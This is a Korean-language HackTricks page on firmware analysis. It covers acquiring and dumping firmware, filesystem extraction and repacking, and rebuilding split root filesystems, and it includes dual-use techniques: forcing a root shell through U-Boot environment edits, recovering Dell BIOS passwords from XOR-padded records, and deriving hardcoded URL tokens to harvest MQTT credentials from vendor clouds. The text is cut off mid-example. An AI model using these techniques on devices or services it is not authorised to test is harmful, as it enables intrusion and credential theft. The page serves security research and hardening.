# <span class="translation-source-anchor" id="firmware-analysis"></span>펌웨어 분석

{{#include ../../banners/hacktricks-training.md}}

DDS/RTPS 서비스 액세스 체인의 펌웨어 복호화 단계는 [Unitree UPK 복합 피벗](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access)을 참조하세요.

## <span class="translation-source-anchor" id="introduction"></span>**소개**

### <span class="translation-source-anchor" id="related-resources"></span>관련 자료

노출된 하드웨어 인터페이스에서 펌웨어를 획득하는 방법은 [UART 콘솔을 이용한 펌웨어 덤프](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) 및 [SPI 플래시 덤프](../hardware-hacking/spi.md#dumping-firmware-from-eeproms)를 참조하세요. 콘솔에 접근하기 전에 부팅 시점의 UART 데이터를 반복적으로 캡처하려면 [SCPI 제어 전원 및 오실로스코프 수집](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi)을 참조하세요.

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

펌웨어는 하드웨어 구성 요소와 사용자가 상호 작용하는 소프트웨어 간의 통신을 관리하고 지원하여 기기가 올바르게 작동하도록 하는 필수 소프트웨어입니다. 펌웨어는 영구 메모리에 저장되므로 기기는 전원이 켜지는 순간부터 중요한 명령에 접근할 수 있으며, 이를 통해 운영 체제가 시작됩니다. 펌웨어를 조사하고 잠재적으로 수정하는 것은 보안 취약점을 식별하는 데 중요한 단계입니다.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**정보 수집**

**정보 수집**은 기기의 구성과 사용 기술을 파악하는 데 중요한 첫 단계입니다. 이 과정에서는 다음과 같은 데이터를 수집합니다:

- CPU 아키텍처 및 실행 중인 운영 체제
- 부트로더 세부 정보
- 하드웨어 구성 및 데이터시트
- 코드베이스 지표 및 소스 위치
- 외부 라이브러리 및 라이선스 유형
- 업데이트 이력 및 규제 인증
- 아키텍처 및 흐름 다이어그램
- 보안 평가 및 식별된 취약점

이러한 목적에는 **오픈 소스 인텔리전스(OSINT)** 도구가 매우 유용하며, 사용 가능한 오픈 소스 소프트웨어 구성 요소를 수동 및 자동 검토 절차로 분석하는 것도 마찬가지로 중요합니다. [Coverity Scan](https://scan.coverity.com) 및 [Semmle의 LGTM](https://lgtm.com/#explore)과 같은 도구는 잠재적인 문제를 찾는 데 활용할 수 있는 무료 정적 분석 기능을 제공합니다.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**펌웨어 획득**

펌웨어는 여러 방법으로 획득할 수 있으며, 각 방법의 복잡성은 서로 다릅니다:

- 소스(개발자, 제조업체)에서 **직접** 획득
- 제공된 지침에 따라 **빌드**
- 공식 지원 사이트에서 **다운로드**
- 호스팅된 펌웨어 파일을 찾기 위해 **Google 도크** 쿼리 활용
- [S3Scanner](https://github.com/sa7mon/S3Scanner) 같은 도구를 사용해 **클라우드 저장소**에 직접 접근
- 중간자 기법으로 **업데이트** 가로채기
- **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash), **PICit** 같은 연결을 통해 기기에서 **추출**
- 기기 통신에서 업데이트 요청을 **스니핑**
- **하드코딩된 업데이트 엔드포인트**를 식별하고 사용
- 부트로더나 네트워크에서 **덤프**
- 다른 방법이 모두 실패하면 적절한 하드웨어 도구를 사용해 저장 칩을 **제거하고 읽기**

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>UART 로그만 있는 경우: 플래시의 U-Boot 환경 변수를 통해 루트 셸 강제 실행

UART RX가 무시되는 경우(로그만 출력되는 경우)에도 오프라인에서 **U-Boot 환경 변수 블롭을 편집**하여 init 셸을 강제로 실행할 수 있습니다.<sup>[[6]](#references)</sup>

1. SOIC-8 클립과 프로그래머(3.3V)를 사용해 SPI 플래시 덤프:
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. U-Boot 환경 변수 파티션을 찾고, `bootargs`에 `init=/bin/sh`를 추가한 다음, 블롭의 **U-Boot 환경 변수 CRC32를 다시 계산**합니다.
3. 환경 변수 파티션만 다시 플래시하고 재부팅하면 UART에 셸이 표시됩니다.

이 방법은 부트로더 셸은 비활성화되어 있지만 외부 플래시 접근으로 환경 변수 파티션을 쓸 수 있는 임베디드 기기에 유용합니다.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>방화벽 복사 작업을 통한 보호 코드 유출

일부 MCU에서는 보호된 애플리케이션 코드가 보호된 플래시를 직접 읽는 대신, 보호 영역 게이트웨이를 호출할 수 있습니다. 애플리케이션 코드 실행 권한을 얻은 후에는 각 게이트웨이 작업을 별도의 메모리 전송 프리미티브로 살펴봅니다. Cypherock X1 사례에서 STM32L4 방화벽 호출 게이트는 작업, 외부 `data` 포인터, 길이, 보호된 `address`를 인수로 받았습니다. 쓰기 작업은 방화벽 코드 영역을 가리키는 `data` 소스 포인터를 거부하지 못했습니다. 호출자는 해당 코드를 직접 읽을 수 없었지만, 게이트웨이 자체는 이를 보호된 비휘발성 저장소에 복사할 수 있었고, 허용된 읽기 작업을 통해 그 내용을 확인할 수 있었습니다.<sup>[[15]](#references)</sup>

이러한 유형의 유출을 재현하려면 해당 읽기 작업이 있는 쓰기 가능한 보호 저장소 페이지를 찾고, 쓰기 소스를 연속된 보호 코드 주소로 설정한 뒤, 저장된 바이트를 읽어옵니다. 쓰기 작업을 반복하기 전에 저장 매체를 확인합니다. 이 사례에서는 플래시였으므로 페이지를 재사용하려면 먼저 지워야 했습니다. 연구진은 유효한 보안 데이터 저장소(Secure Data Storage)의 내용을 지웠다가 복원하는 루틴을 사용한 다음, 지갑 데이터를 덮어쓰지 않고 남은 여유 공간에 코드를 임시 저장했습니다. 이를 위해서는 MCU에서 코드가 실행되고 호출 게이트에 접근할 수 있어야 합니다. 인증되지 않은 호스트에서 직접 읽기를 우회하는 방식은 아닙니다.<sup>[[15]](#references)</sup>

복구한 코드를 통해 [펌웨어 업데이트 및 부팅 무결성의 신뢰 공백](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata)이 드러날 수 있습니다.<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>펌웨어 분석하기

이제 **펌웨어를 확보했으므로**, 펌웨어를 어떻게 다뤄야 할지 파악할 수 있도록 관련 정보를 추출해야 합니다. 이때 사용할 수 있는 도구는 다음과 같습니다.

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

이 도구로 많은 것을 찾지 못했다면 `binwalk -E <bin>`로 이미지의 **엔트로피**를 확인하세요. 엔트로피가 낮으면 암호화되었을 가능성이 낮습니다. 높으면 암호화되었을 가능성이 높습니다(또는 어떤 방식으로든 압축되었을 수 있습니다).

또한 다음 도구를 사용해 **펌웨어에 포함된 파일**을 추출할 수 있습니다.


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

또는 [**binvis.io**](https://binvis.io/#/)([코드](https://code.google.com/archive/p/binvis/))로 파일을 살펴볼 수 있습니다.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>외부 플래시의 원시 디스플레이 에셋

외부 SPI 덤프가 반드시 MCU의 실행 가능한 펌웨어인 것은 아닙니다. Cortex-M 타깃에서는 후보 코드 영역의 시작 부분을 장치 메모리 맵과 비교하세요. 일반적인 벡터 테이블은 SRAM 스택 포인터로 타당한 값과 실행 가능한 메모리에 있는 리셋 핸들러 주소로 시작합니다. 오프셋 0에 벡터 테이블이 없다는 사실만으로 칩 전체에 코드가 없다고 단정할 수는 없습니다. 다른 오프셋과 부팅 구성을 살펴보세요. `binwalk`에서 컨테이너를 찾지 못하면 원시 바이트를 살펴보고, [디코딩된 SPI 캡처](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer)에서 확인한 플래시 읽기 주소를 새 화면을 불러오는 동작과 대조하세요.<sup>[[14]](#references)</sup>

디스플레이 에셋 영역에서는 PNG/JPEG라고 가정하지 말고, 여러 픽셀 형식과 크기를 시도해 보세요. 인용된 장치는 **80×160 RGB565 리틀 엔디언** 프레임을 사용했습니다. 픽셀당 2바이트이므로 프레임 크기는 **25,600바이트** (25KiB)이지 24킬로비트가 아닙니다. 디코딩된 플래시 읽기 주소로 화면 에셋의 오프셋을 확인한 뒤, 연구자는 준비한 이미지를 `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`로 변환하고, 원본 덤프에서 크기가 같은 에셋을 교체한 다음, `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin`으로 기록하고 디스플레이에 새 이미지가 표시되는 것을 확인했습니다. 이는 *외부 디스플레이 에셋*을 쓸 수 있음을 보여줄 뿐, MCU 내부 펌웨어를 추출하거나 다시 플래싱했다는 뜻은 아닙니다. 쓰기 전에 원본 덤프를 보관하고 크기, 바이트 순서, 오프셋, 교체 길이를 확인하세요.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>차분 플래시 분석 및 복구 가능한 XOR 비밀 저장소

펌웨어 설정의 저장 형식이 문서화되어 있지 않다면, 먼저 일치하는 플래시 읽기를 여러 번 수행하고 설정을 **정확히 하나만** 변경한 뒤 전체 칩을 다시 덤프하여 오프셋을 비교하세요. 값을 통제해 실험을 반복하면 해당 설정과 카운터 및 쓰기 메타데이터를 구별할 수 있습니다. 변경 내용이 기존 위치가 아니라 새 오프셋에 나타나면 추가 전용 또는 로그 구조형 저장소임을 나타냅니다. 삭제되었거나 삭제 표시된 항목도 보존하세요. 해당 페이로드 바이트를 복구할 수 있을지 모릅니다.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

영역을 찾은 뒤에는 `binwalk` 같은 도구로 펌웨어 모듈을 추출하고 Ghidra에서 기록기와 검증기의 동작을 역공학하세요. 암호문 패턴만으로 방식을 추측하지 말고, 코드에서 필드 경계, 패딩, 키 인덱싱, 키 파생 방식을 확인하세요.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>암호화된 0 패딩에서 키 복구하기

[XOR 기반 암호화](../../crypto/symmetric/#xor-based-encryption)에 설명된 것처럼, 알려진 평문을 통해 같은 오프셋의 키스트림 바이트를 알아낼 수 있습니다. 반복 XOR 키의 모든 인덱스에 걸쳐 0 패딩이 채워지는 고정 크기 필드는 특히 취약합니다. 암호화된 패딩이 키 바이트를 그대로 드러내기 때문입니다. `0x00 XOR key_byte = key_byte`. 모든 키 인덱스가 포함된다면, 암호문 끝부분에서 키를 재구성하고 데이터가 채워진 바이트를 복호화하세요.<sup>[[12]](#references)</sup>

취약한 Dell DVAR BIOS 암호 형식이 구체적인 예입니다. 32바이트 필드의 `0` 바이트는 평문이고, `1..31` 바이트에는 20바이트 반복 키가 사용됩니다.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

암호 길이가 `L`이면, `L..31` 위치는 XOR 적용 전 0이었습니다. `L <= 12`일 때 이 위치들이 모든 키 인덱스를 포함하므로, 무차별 대입 없이 전체 키와 암호를 복구할 수 있습니다:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>과거 기록에서 키 추출하기

각 기록을 따로 분석하지 마세요. DVAR 키는 대략 `modified_md5(device_seed || variable_GUID || password[0])` 형태로 도출됩니다. 장치 시드와 GUID는 고정이며, 암호에 따라 달라지는 입력은 평문 상태인 첫 번째 바이트뿐입니다. 따라서 장치당 키는 최대 256개이며, 같은 바이트로 시작하는 기록은 같은 키를 공유합니다. 활성 기록과 삭제된 기록을 해당 바이트별로 그룹화하세요. 짧은 과거 기록의 패딩에서 전체 키가 유출되면, 자체 패딩만으로는 키를 알아내기 어려운 현재의 더 긴 기록도 복호화할 수 있습니다. 따라서 암호를 변경할 때 기존 암호문을 삭제하지 않고 삭제 표시만 하면 노출 위험이 커질 수 있습니다.<sup>[[12]](#references)</sup>

[`dellpwn`](https://github.com/R3n5k1/dellpwn) 도구는 DVAR을 찾고, 후보 기록을 검증하고, 암호를 복구하며, 저장된 원시 바이트와 키 바이트를 표시할 수 있습니다. 체크아웃에서 빌드한 다음 검증된 플래시 이미지에서 다음과 같이 검색하세요:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

직접 파서를 작성할 때는 레코드 구조, 출력 가능한 문자 제약, 0 패딩 검사, 키 엔트로피, 키가 반복되는 구간의 일관성을 활용해 오탐을 걸러내세요. 여러 덤프에서 쓰기마다 드문 비트 반전이 나타나면, 관측된 마스크를 열거하고 이러한 제약을 이용해 수정 후보의 우선순위를 정하세요. 다만 휴리스틱 결과를 정확한 복구 결과로 제시하지 말고, 모호한 문자는 모호하다고 보고하세요.<sup>[[12]](#references)</sup>

암호 검증 정보는 복호화 가능한 암호문이 아니라 솔트를 적용하고 반복 계산한 단방향 해시로 저장해야 합니다. 로그 구조형 저장소에서는 교체된 비밀 데이터도 안전하게 제거해야 합니다.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>파일 시스템 가져오기

앞서 설명한 주석 처리된 도구를 사용했다면`binwalk -ev <bin>`, **파일 시스템을 추출**할 수 있었을 것입니다.\
Binwalk는 보통 **파일 시스템 유형을 이름으로 하는 폴더** 안에 파일 시스템을 추출하며, 대개 squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs 중 하나입니다.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>파일 시스템 수동 추출

경우에 따라 binwalk의 시그니처에 **파일 시스템의 매직 바이트가 없을 수 있습니다**. 이 경우 binwalk를 사용해 **파일 시스템의 오프셋을 찾고 압축된 파일 시스템을 바이너리에서 분리한 다음** , 아래 단계에 따라 유형에 맞게 **수동으로 추출**하세요.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

다음 **dd 명령**을 실행해 Squashfs 파일 시스템을 분리하세요.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

대신 다음 명령을 실행해도 됩니다.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- squashfs의 경우(위 예제에서 사용)

`$ unsquashfs dir.squashfs`

이후 파일은 "`squashfs-root`" 디렉터리에 있습니다.

- CPIO 아카이브 파일

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- jffs2 파일 시스템의 경우

`$ jefferson rootfsfile.jffs2`

- NAND 플래시를 사용하는 ubifs 파일시스템의 경우

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>raw 플래시 이미지 안의 SquashFS 루트 파일 시스템 다시 패키징하기

raw 플래시 덤프의 SquashFS 루트 파일 시스템을 수정하려면 대상 장치의 파티션 테이블에서 파티션의 시작 위치와 길이를 확인한 다음 해당 영역만 추출합니다. 문서화된 128MiB Contra Pocket Player 덤프에서는 루트 파일 시스템이 LBA 32768에서 시작하며 512바이트 섹터 133120개(65MiB)에 걸쳐 있습니다. 원래 gzip 압축 방식과 131072바이트 블록 크기를 사용해 다시 빌드합니다. 전체 덤프의 사본에 기록하기 전에 결과물이 파티션 크기에 맞는지 확인합니다. 최종 RockUSB 쓰기 과정은 장치마다 다릅니다. 이 절차는 다른 장치의 펌웨어 서명 검사를 우회하지 않습니다.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

압축을 풀고 다시 패키징할 때는 대소문자를 구분하는 파일 시스템을 사용하세요. 이 루트 파일 시스템에는 `libMali.so`와 `libmali.so` 심볼릭 링크가 모두 들어 있습니다. 대소문자를 구분하지 않는 macOS 볼륨에서는 `unsquashfs`가 둘 다 만들 수 없습니다. 누락된 링크 때문에 다시 플래시한 후 RetroArch가 실행되지 않을 수 있습니다. 이미지를 다시 빌드하기 전에 두 링크가 모두 압축 해제 과정에서 유지되었는지 확인하세요.<sup>[[20]](#references)</sup>

파티션 테이블 해석에 관해서는 [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table)를 참조하세요. 서명 검증에 관한 설명은 [펌웨어 무결성](firmware-integrity.md)을 참조하세요.

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>분할된 임베디드 루트 파일시스템 재구성

원시 eMMC/SSD 덤프에 유효한 파일시스템 헤더가 있지만 메타데이터 오프셋이 명목 파티션 범위를 벗어난다면, 즉시 손상된 것으로 분류하지 마세요. 임베디드 부팅 코드는 Device Mapper를 사용해 여러 물리 범위에서 실제 루트 장치를 구성할 수 있으므로, GPT 파티션 하나만 카빙하면 첫 번째 세그먼트만 얻을 수 있습니다.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>전체 미디어 이미지 우선 분류

먼저 이미지 획득이 완료되었고 크기가 안정적이며, 이미지에 쓰기 작업을 수행 중인 프로세스가 없는지 확인하세요. 파일 이름에 시작/끝 주소가 인코딩되어 있다면 해당 범위를 실제 바이트 수와 비교하세요. 읽기 전용 모드에서 GPT를 복구하고 필요한 범위만 연결하세요. 신뢰할 수 없는 물리 볼륨에 대해 워크스테이션에서 `vgchange -ay`를 실행**하지 마세요** . 볼륨 그룹 충돌과 의도치 않은 쓰기가 발생할 수 있습니다.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

원래의 init 로직이나 LVM 스택에서 전체 이미지를 확인해야 한다면 일회용 VM을 사용하는 편이 좋습니다. 표준 부팅 파티션의 과거 부팅 로그가 특히 유용합니다. 부트로더가 독점 컨테이너의 오프셋, 구성 요소 길이, 슬롯 선택, 정렬 규칙 및 서명 검증 정보를 로그로 남겼을 수 있습니다. 이 값을 사용해 임베디드 명령줄/커널/initramfs를 카빙한 다음, `file`, 매직 바이트 및 `binwalk`로 각 출력물을 개별 검증하세요. 컨테이너 끝까지 읽으면 initrd, ACPI 객체, 또는 서명이 커널에 실수로 덧붙을 수 있습니다.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>부팅 시점의 블록 맵 복구

커널의 initramfs를 추출하고 `/init`과 스토리지 라이브러리를 역공학하세요. [리버싱 도구 및 기본 방법](../../reversing/reversing-tools-basic-methods/)에서 `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` 및 파티션 경로에 대한 문자열 참조를 따라가세요. 그런 다음 활성 A/B 슬롯을 선택하고 테이블을 구성하는 코드를 추적하세요. radare2를 시작할 때 유용한 명령은 `r2 -A init`, `afl`, `pdf @ main` 및 `pdf @ fcn.xxxxx`입니다.<sup>[[9]](#references)</sup>

linear 타깃은 가상 장치의 연속된 범위를 하나 이상의 백킹 장치 범위에 매핑합니다. 복구한 2세그먼트 테이블은 일반적으로 다음과 같은 형태입니다(모든 위치와 길이의 단위는 512바이트 섹터).<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

정수 폭, 시프트 및 단위 변환을 포함해 기계어 코드의 산술 연산을 정확히 재현하세요. 예를 들어 다음 식은 바이트 크기를 4KiB 경계까지 내림한 뒤 512바이트 섹터 단위로 변환합니다. 이를 `p4_bytes // 512`로 바꾸면 파티션이 페이지 경계에 맞지 않을 때마다 선택된 후반부가 `p4_bytes % 4096`만큼 어긋납니다.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

전체 미디어 덤프를 메모리에 적재하는 대신, 테이블 순서대로 제한된 크기의 청크를 복사해 평면 분석 이미지를 재구성하세요. 이 방법은 호스트 측 매퍼 장치를 만드는 일도 방지합니다. GPT에서 얻은 오프셋, 역산한 섹터 수 및 결과 출력 길이를 각각 별도의 어서션으로 유지하세요.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>손상과 일정한 재구성 오류 구분하기

SquashFS의 경우 `hsqs` 매직을 확인하고, `unsquashfs`를 실행하기 전에 슈퍼블록 오프셋 40의 리틀 엔디안 64비트 `bytes_used` 필드를 디코딩하세요. 여러 서로 관련 없는 구조에서 추출이 실패하면 예상 위치 주변의 넓은 범위를 검색하고, 압축 해제 가능한 메타데이터 블록, 연속해서 유효한 여러 디렉터리 항목, 그럴듯한 inode 필드, inode 개수와 일치하는 루트 inode 또는 유효한 무결성 메타데이터 구조처럼 강력한 구조적 후보가 있는지 확인하세요. 마법의 일치 항목 하나만으로는 충분하지 않습니다.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

동일한 부호 있는 델타로 디렉터리 메타데이터와 verity 레코드처럼 서로 독립적인 구조가 유효해진다면, 바이트 누락보다는 세그먼트 시작 위치의 체계적인 오류일 가능성이 큽니다. 고아 데이터 복구나 파일 시스템 메타데이터 패치를 시도하기 전에, 역산을 다시 확인하고 버려진 나머지 값, 부호 처리, 오버플로 또는 섹터/페이지 반올림을 살펴보세요.<sup>[[9]](#references)</sup>

마지막으로 보호 경계를 구분하세요. TPM으로 봉인된 LUKS 볼륨은 데이터 기밀성을 보호하는 반면, 서명된 dm-verity 매핑은 루트 파일 시스템의 무결성을 보호합니다. 소프트웨어 TPM은 원래 물리적 TPM에 봉인된 키를 복구하지 못하며, verity 검증을 생략하는 연구용 init으로 수정된 SquashFS를 부팅해도 서명을 위조하거나 dm-verity를 무력화하는 것은 아닙니다.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>펌웨어 분석

펌웨어를 확보한 후에는 구조와 잠재적 취약점을 파악하기 위해 펌웨어를 분석하는 것이 중요합니다. 이 과정에서는 다양한 도구를 사용해 펌웨어 이미지를 분석하고 유용한 데이터를 추출합니다.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>초기 분석 도구

펌웨어 분석 도구와 참고 자료를 더 알아보려면 [타사 도구 및 리소스의 펌웨어 섹션](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware)을 참조하세요.

바이너리 파일(이하 `<bin>`)을 처음 검사할 때 사용할 명령어 모음이 제공됩니다. 이 명령어를 사용하면 파일 형식 식별, 문자열 추출, 바이너리 데이터 분석, 파티션 및 파일 시스템 세부 정보 파악이 가능합니다:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

이미지의 암호화 여부를 평가하려면 `binwalk -E <bin>`로 **엔트로피**를 확인합니다. 엔트로피가 낮으면 암호화되지 않았을 가능성이 높고, 높으면 암호화 또는 압축되었을 가능성이 있습니다.

**내장 파일**을 추출하려면 **file-data-carving-recovery-tools** 문서와 파일 검사에 사용할 수 있는 **binvis.io** 등의 도구 및 리소스를 권장합니다.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>파일 시스템 추출

`binwalk -ev <bin>`를 사용하면 보통 파일 시스템을 추출할 수 있으며, 대개 파일 시스템 유형을 따르는 디렉터리(예: squashfs, ubifs)에 저장됩니다. 하지만 매직 바이트가 없어 **binwalk**가 파일 시스템 유형을 인식하지 못하는 경우에는 수동으로 추출해야 합니다. 먼저 `binwalk`로 파일 시스템의 오프셋을 찾은 다음, `dd` 명령으로 파일 시스템을 잘라내어 추출합니다:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

그런 다음 파일 시스템 유형(squashfs, cpio, jffs2, ubifs 등)에 따라 서로 다른 명령어를 사용해 내용을 수동으로 추출합니다.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>파일 시스템 분석

파일 시스템을 추출하고 나면 보안 결함을 찾기 시작합니다. 안전하지 않은 네트워크 데몬, 하드코딩된 자격 증명, API 엔드포인트, 업데이트 서버 기능, 컴파일되지 않은 코드, 시작 스크립트 및 오프라인 분석을 위한 컴파일된 바이너리를 살펴봅니다.

검사할 **주요 위치**와 **항목**은 다음과 같습니다:

- 사용자 자격 증명이 있는 **etc/shadow** 및 **etc/passwd**
- **etc/ssl**의 SSL 인증서 및 키
- 잠재적 취약점이 있는지 확인할 구성 파일 및 스크립트 파일
- 추가 분석이 필요한 내장 바이너리
- 일반적인 IoT 기기 웹 서버 및 바이너리

파일 시스템에서 민감한 정보와 취약점을 찾아내는 데 도움이 되는 도구는 다음과 같습니다.

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) 및 [**Firmwalker**](https://github.com/craigz28/firmwalker): 민감한 정보 검색
- [**펌웨어 분석 및 비교 도구(FACT)**](https://github.com/fkie-cad/FACT_core): 종합적인 펌웨어 분석
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), 및 [**EMBA**](https://github.com/e-m-b-a/emba): 정적 및 동적 분석

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>컴파일된 바이너리의 보안 검사

파일 시스템에서 발견되는 소스 코드와 컴파일된 바이너리는 모두 취약점이 있는지 면밀히 살펴봐야 합니다. Unix 바이너리용 **checksec.sh**와 Windows 바이너리용 **PESecurity** 같은 도구를 사용하면 악용될 수 있는 보호 기능이 없는 바이너리를 식별할 수 있습니다.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>파생 URL 토큰을 통한 클라우드 구성 및 MQTT 자격 증명 수집

많은 IoT 허브는 다음과 같은 클라우드 엔드포인트에서 기기별 구성을 가져옵니다.<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

펌웨어를 분석하다 보면 `<token>`가 하드코딩된 비밀 키를 사용해 기기 ID로부터 로컬에서 파생되는 것을 확인할 수 있습니다. 예를 들면 다음과 같습니다.

- token = MD5( deviceId || STATIC_KEY )이며, 대문자 16진수로 표현됨

이 설계에서는 기기 ID와 STATIC_KEY를 알아낸 누구나 URL을 재구성해 클라우드 구성을 가져올 수 있으며, 이 과정에서 평문 MQTT 자격 증명과 토픽 접두사가 노출되는 경우가 많습니다.

실무 워크플로:

1) UART 부팅 로그에서 deviceId 추출

- 3.3V UART 어댑터(TX/RX/GND)를 연결하고 로그를 캡처합니다.

```bash
picocom -b 115200 /dev/ttyUSB0
```

- 클라우드 구성 URL 패턴과 브로커 주소를 출력하는 줄을 찾습니다. 예를 들면 다음과 같습니다.

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) 펌웨어에서 STATIC_KEY 및 토큰 알고리즘 복구

- 바이너리를 Ghidra/radare2에 로드한 뒤 구성 경로("/pf/") 또는 MD5 사용 부분을 검색합니다.
- 알고리즘을 확인합니다(예: MD5(deviceId||STATIC_KEY)).
- Bash에서 토큰을 파생하고 다이제스트를 대문자로 변환합니다.

```bash
DEVICE_ID="d88b00112233"
